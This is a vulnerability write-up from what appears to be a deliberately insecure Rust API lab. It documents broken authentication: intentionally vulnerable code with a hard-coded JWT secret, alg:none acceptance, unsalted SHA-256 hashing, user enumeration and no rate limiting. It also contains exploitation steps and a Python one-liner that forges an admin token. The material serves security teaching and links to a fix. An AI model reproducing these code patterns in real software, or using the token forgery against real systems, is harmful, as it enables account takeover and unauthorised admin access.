# V02 — Broken Authentication

## Metadata

| Field              | Value                                        |
|--------------------|----------------------------------------------|
| **ID**             | V02                                          |
| **Title**          | Broken Authentication                        |
| **OWASP Mapping**  | API2:2023 — Broken Authentication            |
| **Affected Endpoint(s)** | `POST /auth/register`, `POST /auth/login`, all JWT-protected routes |
| **Severity**       | Critical (CVSS 9.8)                          |

## Description

The authentication system contains multiple compounding flaws that allow an attacker to forge tokens, enumerate users, brute-force credentials, and trivially crack stolen password hashes. Five distinct sub-vulnerabilities are present:

1. **Weak JWT secret** — Tokens are signed with the hard-coded string `"secret123"`.
2. **No algorithm validation** — The JWT verification accepts `alg: none`, allowing unsigned tokens.
3. **Weak password hashing** — Passwords are stored as unsalted SHA-256 hashes.
4. **User enumeration** — Login returns distinct error messages for "unknown email" vs "wrong password".
5. **No rate limiting on login** — No cap on login attempts, enabling brute-force attacks.

## Vulnerable Code Pattern

### (a) Weak JWT Secret

```rust
// Hard-coded weak secret
const JWT_SECRET: &str = "secret123";

fn sign_jwt(user_id: Uuid, role: &str) -> String {
    let claims = Claims {
        sub: user_id.to_string(),
        role: role.to_string(),
        exp: (Utc::now() + Duration::hours(24)).timestamp() as usize,
    };
    // BUG: trivially guessable secret
    encode(
        &Header::default(),
        &claims,
        &EncodingKey::from_secret(JWT_SECRET.as_bytes()),
    )
    .unwrap()
}
```

### (b) No Algorithm Validation

```rust
fn verify_jwt(token: &str) -> Result<Claims, AppError> {
    // BUG: default Validation does not pin algorithm
    let validation = Validation::default();
    // Accepts alg: "none" — attacker can craft unsigned token
    let data = decode::<Claims>(
        token,
        &DecodingKey::from_secret(JWT_SECRET.as_bytes()),
        &validation,
    )?;
    Ok(data.claims)
}
```

### (c) Unsalted SHA-256 Password Hashing

```rust
use sha2::{Sha256, Digest};

fn hash_password(password: &str) -> String {
    // BUG: no salt, fast hash — rainbow-table / GPU crackable in seconds
    let hash = Sha256::digest(password.as_bytes());
    format!("sha256${:x}", hash)
}

fn verify_password(password: &str, stored: &str) -> bool {
    let candidate = hash_password(password);
    candidate == stored
}
```

### (d) User Enumeration via Error Messages

```rust
async fn login(
    State(pool): State<PgPool>,
    Json(body): Json<LoginRequest>,
) -> Result<Json<LoginResponse>, AppError> {
    let user = sqlx::query_as!(User, "SELECT * FROM users WHERE email = $1", body.email)
        .fetch_optional(&pool)
        .await?;

    let user = match user {
        Some(u) => u,
        // BUG: reveals that the email doesn't exist
        None => return Err(AppError::Unauthorized("User not found".into())),
    };

    if !verify_password(&body.password, &user.password_hash) {
        // BUG: different message reveals the email IS valid
        return Err(AppError::Unauthorized("Wrong password".into()));
    }

    let token = sign_jwt(user.id, &user.role);
    Ok(Json(LoginResponse { token }))
}
```

### (e) No Rate Limiting on Login

```rust
// Router setup — login has no rate-limiting layer
let app = Router::new()
    .route("/auth/login", post(login))    // BUG: unlimited attempts
    .route("/auth/register", post(register))
    .with_state(pool);
```

## Exploitation Steps

1. **Token forgery (alg:none)**: Craft a JWT with `{"alg":"none"}` header and arbitrary claims. Send it as `Authorization: Bearer <token>`. The server accepts it.
2. **Secret cracking**: Run `hashcat` or `jwt_tool` against a captured token with wordlist — `secret123` cracks instantly.
3. **User enumeration**: POST to `/auth/login` with `{"email":"test@x.com","password":"x"}`. If response says "User not found", the email is unregistered; "Wrong password" confirms it exists.
4. **Brute force**: Automate login requests with a password wordlist — no lockout, no rate limit, no delay.
5. **Password cracking**: If the database is leaked (via V10 SQLi), crack SHA-256 hashes against a rainbow table — `password123` resolves in milliseconds.

## Expected PoC Output

```text
# alg:none token forgery
$ python3 -c "
import base64, json
header = base64.urlsafe_b64encode(json.dumps({'alg':'none','typ':'JWT'}).encode()).rstrip(b'=')
payload = base64.urlsafe_b64encode(json.dumps({'sub':'<admin_uuid>','role':'admin','exp':9999999999}).encode()).rstrip(b'=')
print(f'{header.decode()}.{payload.decode()}.')
"
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiI8YWRtaW5fdXVpZD4iLCJyb2xlIjoiYWRtaW4iLCJleHAiOjk5OTk5OTk5OTl9.

# User enumeration
POST /auth/login  {"email":"alice@lab.local","password":"wrong"}
→ 401 {"error": "Wrong password"}          ← email exists

POST /auth/login  {"email":"nobody@lab.local","password":"wrong"}
→ 401 {"error": "User not found"}          ← email does not exist
```

## Root Cause Analysis

- **Weak secret**: Hard-coded credential instead of a cryptographically random secret loaded from environment/secrets manager.
- **Algorithm confusion**: The JWT library's default `Validation` struct does not restrict accepted algorithms; the `none` algorithm bypass is a well-known attack.
- **SHA-256 without salt**: SHA-256 is a fast hash designed for data integrity, not password storage. Without a per-user salt, identical passwords produce identical hashes, enabling rainbow-table attacks.
- **Distinct error messages**: Developers provided user-friendly error text without considering that it leaks account existence information.
- **No rate limiting**: No middleware (e.g., `tower::limit::RateLimitLayer`) applied to the login route.

## Impact

- **Token forgery** grants instant admin access to the entire API.
- **User enumeration** + **brute force** allows credential stuffing with no defensive friction.
- **Weak hashing** means any database leak (see V10) immediately compromises all passwords.
- Combined, these flaws grant full unauthenticated access to the system.

## Fix Reference

→ See [F02 — Broken Auth Fix](../06-fixes/F02-broken-auth-fix.md)

## Exploit Script Reference

→ See [`scripts/exploits/e02-broken-auth.sh`](../../scripts/exploits/e02-broken-auth.sh)
